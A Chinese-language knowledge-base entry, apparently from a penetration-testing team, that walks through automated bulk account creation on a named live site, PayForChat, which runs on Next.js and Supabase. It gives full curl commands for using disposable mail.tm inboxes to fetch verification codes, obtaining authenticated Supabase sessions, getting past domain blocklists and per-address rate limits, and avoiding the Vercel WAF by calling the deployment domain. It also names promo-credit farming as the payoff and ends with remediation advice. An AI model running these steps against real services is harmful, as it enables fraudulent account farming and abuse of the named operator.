# PayForChat 注册链全自动开号闭环 → 真实 Supabase authenticated 会话

> **命名说明**：原始材料中的 `vecommand execution validationl.app` 系「vercel.app」被文本处理污染的写法，本文按实际域名 `<project>.vercel.app` 书写，复现时以 DNS/TLS 实测为准。
> **同源前置**：为什么必须打 `<project>.vercel.app` 而不是主域，见 kb#27256（Vercel Security Checkpoint 的 challenge 绑在自定义域名上、不绑 deployment）。本条只讲**建号闭环与会话取得**，不重复 WAF 绕过过程。

## 一句话结论

`/api/auth/*` 注册链**零门槛**：无图形验证码、无邀请码、发码与建号均无有效频控。任意可收信的一次性邮箱即可程序化完成「发码 → 第三方自助收真码 → verify-email → signup → login」，拿到真实账号（自增 `user.id` + `referralCode`）与真实 Supabase GoTrue `authenticated` 会话（`access_token` + `refresh_token` + `sb-<ref>-auth-token` Cookie）。

附带价值：站点自建的 `/api/auth/signup` 走服务端（service role）建号，**绕开了 Supabase 原生 `/auth/v1/signup` 在本项目上恒 500 的故障** —— 这是该站目前唯一可用的开号口，也是后续任何需要登录态的业务测试的起步通道。

## 适用面 / 判型

- Next.js + Supabase 自研站点，认证走自研 `/api/auth/*` 包装层而非直接打 Supabase。
- 判型：`POST /api/auth/send-verification` 存在且无名额/图形码前置；`POST /api/auth/login` 返回体里含 `data.session.access_token`（说明是服务端代签 Supabase 会话）；登录响应头带 `sb-<projectref>-auth-token`。
- 只要该包装层把「发码 / 校验 / 建号 / 登录」拆成四个独立端点，逐环验证即可判断门槛是否真的存在。

## 前置条件

1. 零账号、零 Cookie、零图形码 token。
2. 一个**未被目标一次性邮箱黑名单拦截**的邮箱域。实测 mail.tm 的 `fldubai.com` 放行；`example.com` 被拒（400「该邮箱不可用于注册」，站点内部有 `pfc_signup_blocked_email_domain` 之类的静态域名单）。
3. `curl --noproxy '*'` 直连（走平台/企业代理会 TLS 000 或被改写）。
4. 命中的主机必须是同 deployment 的默认域 `<project>.vercel.app`；主域 `www.<主域>` 全路径 403 + `x-vercel-mitigated: challenge`。
5. 爆破/批量场景注意：单邮箱发码有 ~60s 频控（429「请 60 秒后重试」），不是失败；换邮箱即可继续。

## 复现步骤

### 0) 造一个一次性邮箱（示例 mail.tm）

```bash
BASE='https://<project>.vercel.app'          # 本实例 https://payforchat.vercel.app
MAIL='pfcprobe0001@fldubai.com'              # 换未在黑名单的域；每次造号换地址
MPASS='<PROBE_PASSWORD>'

curl -sS -k -m 20 https://api.mail.tm/accounts \
  -H 'Content-Type: application/json' \
  -d "{\"address\":\"$MAIL\",\"password\":\"$MPASS\"}"
# → 201 {"id":"...","address":"pfcprobe0001@fldubai.com"}

MT=$(curl -sS -k -m 20 https://api.mail.tm/token \
  -H 'Content-Type: application/json' \
  -d "{\"address\":\"$MAIL\",\"password\":\"$MPASS\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')
```

### 1) 发码（零凭据）

```bash
curl -sS -k --noproxy '*' -m 20 -D- \
  -X POST "$BASE/api/auth/send-verification" \
  -H 'Content-Type: application/json' \
  --data "{\"email\":\"$MAIL\"}"
# → 200 {"success":true,"message":"验证码已发送，请查收邮件","expiresInMinutes":15}
#   失败分支：400「该邮箱不可用于注册」= 域名被黑名单；429「请 60 秒后重试」= 单邮箱频控
```

### 2) 第三方自助取真码

```bash
curl -sS -k -m 20 "https://api.mail.tm/messages?page=1" \
  -H "Authorization: Bearer $MT"
# → [{"from":{"address":"support@<主域>","name":"... Support"},
#     "subject":"715339 是您的 PayForChat 验证码", ...}]
CODE=$(...从 subject/intro 抽 6 位数字...)
```

### 3) 先校验邮箱，再建号（**顺序不能反**）

```bash
curl -sS -k --noproxy '*' -m 20 \
  -X POST "$BASE/api/auth/verify-email" \
  -H 'Content-Type: application/json' \
  --data "{\"email\":\"$MAIL\",\"code\":\"$CODE\"}"
# → 200 {"success":true,"message":"邮箱验证成功","verified":true}
#   错码：400 {"success":false,"message":"验证码错误，还剩 4 次机会","remainingAttempts":4}

curl -sS -k --noproxy '*' -m 20 \
  -X POST "$BASE/api/auth/signup" \
  -H 'Content-Type: application/json' \
  --data "{\"email\":\"$MAIL\",\"code\":\"$CODE\",\"password\":\"<PROBE_PASSWORD>\"}"
# → 200 {"success":true,"message":"注册成功",
#        "data":{"user":{"id":19019,"email":"...","referralCode":"DTCCFGZR"}}}
#   先 signup 后 verify：400「邮箱未验证或验证已过期」
```

### 4) 登录取会话

```bash
curl -sS -k --noproxy '*' -m 20 -D- \
  -X POST "$BASE/api/auth/login" \
  -H 'Content-Type: application/json' \
  --data "{\"email\":\"$MAIL\",\"password\":\"<PROBE_PASSWORD>\"}"
```

期望（关键字段逐项核）：

```jsonc
200 {
  "success": true,
  "data": {
    "session": {
      "access_token": "eyJhbGciOiJIUzI1NiIsImtpZCI6...",   // 真 Supabase JWT
      "token_type": "bearer",
      "expires_in": 3600,
      "refresh_token": "<REDACTED>",
      "user": {
        "id": "14bfc64f-5da5-4516-b963-4e9ebd39535e",        // Supabase auth uid（与业务自增 id 不同）
        "role": "authenticated",
        "app_metadata": { "pfc_signup": "server", "provider": "email" }
      }
    }
  }
}
// 响应头同时下发：
// set-cookie: sb-<projectref>-auth-token=base64-<完整会话>
```

`app_metadata.pfc_signup = "server"` 是关键指纹：证明该账号由站点服务端（service role）代建，而非 Supabase 自助注册通道。

## 判据汇总（五连，缺一不算成立）

| # | 判据 | 阴性对照 |
|---|---|---|
| 1 | 发码 200 `success:true` 且 `expiresInMinutes` 有值 | 400「该邮箱不可用于注册」/ 429 频控 |
| 2 | 第三方邮箱真实收到站点来信，subject 内含 6 位明文码 | 收不到信 = 邮件发送是假成功 |
| 3 | verify-email 200 `verified:true` | 错码必须 400 且 `remainingAttempts` 递减（否则是静态兜底） |
| 4 | signup 200 且返回自增 `user.id` + `referralCode` | 400「邮箱未验证或验证已过期」 |
| 5 | login 200 且 `session.user.role === "authenticated"` + 有 `refresh_token` + Set-Cookie `sb-*-auth-token` | 仅返回 user 无 session = 未真签发 |

## 能力边界（不要超卖）

- **业务数据未取得**：带 `Authorization: Bearer <access_token>` 打 `/api/users/accounts`、`/api/users/orders`、`/api/notifications`、`/api/users/billing-profile`、`/api/users/token-update-requests` → 全部 `401 {"success":false,"message":"请先登录"}`。
- 结论：业务路由**只认 Cookie、不读 Authorization 头**；而 `sb-*-auth-token` Cookie 的作用域是默认域 `*.vercel.app`，与主域 `www.<主域>` 不共享。
- 下一步换信道方向（未验证，仅记录）：把该 Cookie 在 Cookie 域匹配的主机上复用（主域被 403 challenge 挡住 → 需配合 kb#27256 的思路或以 Cookie 域为准重试），不要再用 `Authorization` 头。

## 危害

- 注册闸门名义上存在（要邮箱验证码），实际只依赖「能收到信」——一次性邮箱即可批量闭环，无图形码、无 IP/设备维度的有效频控（仅单邮箱 60s）。
- 可无限造号 → 新手优惠/兑换码/试用额度的薅取面；也是后续越权、业务逻辑测试的批量身份来源。
- 该通道同时是 Supabase 原生 signup 故障（恒 500）下的**唯一开号口**，意味着站方无法靠关掉自研端点来止血。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 任何 `/api/*` 返回 403 + `x-vercel-mitigated: challenge` | 打在自定义主域上了；换同 deployment 的 `<project>.vercel.app`（kb#27256） |
| TLS 000 / 连接被重置 | 走了代理，必须 `--noproxy '*'` |
| 发码 400「该邮箱不可用于注册」 | 邮箱域在站方黑名单，换域（mail.tm 可多域切换；或自建 catch-all / sslip.io 隐式 MX） |
| 发码 429「请 60 秒后重试」 | 单邮箱 60s 频控，等待或换地址 |
| signup 400「邮箱未验证或验证已过期」 | 顺序错（先 signup 了）或超过 15 分钟有效期；严格按 send→verify→signup |
| verify 400「验证码错误，还剩 N 次」 | 码取错（注意 subject 里的 6 位数字，非 intro 里的其它数字）或已过期 |
| login 200 但没有 session | 该构建改用了别的会话载体；检查响应头 Set-Cookie，以及 `data.session` 是否被移到 `data.token` |
| 拿到 token 但业务接口 401 | 预期行为，见「能力边界」；不要用 Authorization 头 |

## 修复建议

1. 发码端点接入图形/行为验证码或工作量证明，并对邮箱域做「MX + 一次性邮箱源名单」双重判定，而不是静态串名单。
2. 按 IP / 设备指纹 / 号段做发码与建号频控（当前只有单邮箱 60s）。
3. 注册成功后置风控（新号冻结兑换/优惠能力，直到完成真实支付/手机绑定）。
4. 业务鉴权同时接受 Cookie 与 `Authorization: Bearer`（统一鉴权中间件），避免「拿到会话却读不到业务」这种既影响可用性又掩盖真实危害的状态。